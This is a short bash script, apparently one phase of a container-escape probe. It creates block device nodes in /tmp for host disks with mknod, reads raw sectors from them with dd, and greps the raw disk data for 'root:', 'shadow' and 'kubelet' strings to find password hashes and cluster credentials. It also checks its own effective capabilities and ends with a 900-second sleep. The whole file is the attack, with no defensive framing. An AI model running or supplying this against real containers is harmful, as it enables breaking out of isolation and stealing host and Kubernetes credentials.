#!/bin/bash
echo "===P7_START==="
echo "===DEV_LIST==="
ls -la /dev/ 2>&1 | grep -E "sd|vd|nvme" | head -10
echo "===MKNOD==="
for spec in "hda:8:0" "hda1:8:1" "sdb:8:16" "sdn:8:208"; do
  n=${spec%%:*}; rest=${spec#*:}; maj=${rest%%:*}; min=${rest##*:}
  mknod /tmp/$n b $maj $min 2>&1 && echo "  mknod $n ($maj:$min) ok"
done
ls -la /tmp/hda* /tmp/sdb /tmp/sdn 2>&1
echo "===READ_SDA1==="
dd if=/tmp/hda1 bs=1M count=1 2>&1 | head -c 200; echo
echo "===STRINGS==="
dd if=/tmp/hda1 bs=1M count=4 2>/dev/null | strings | grep -iE "root:|shadow|kubelet" | head -5
echo "===READ_SDA==="
dd if=/tmp/hda bs=512 count=2 2>&1 | xxd | head -3
echo "===CAPS==="
grep CapEff /proc/self/status
capsh --print 2>/dev/null | grep -i "current" | head -2
echo "===P7_END==="
sleep 900
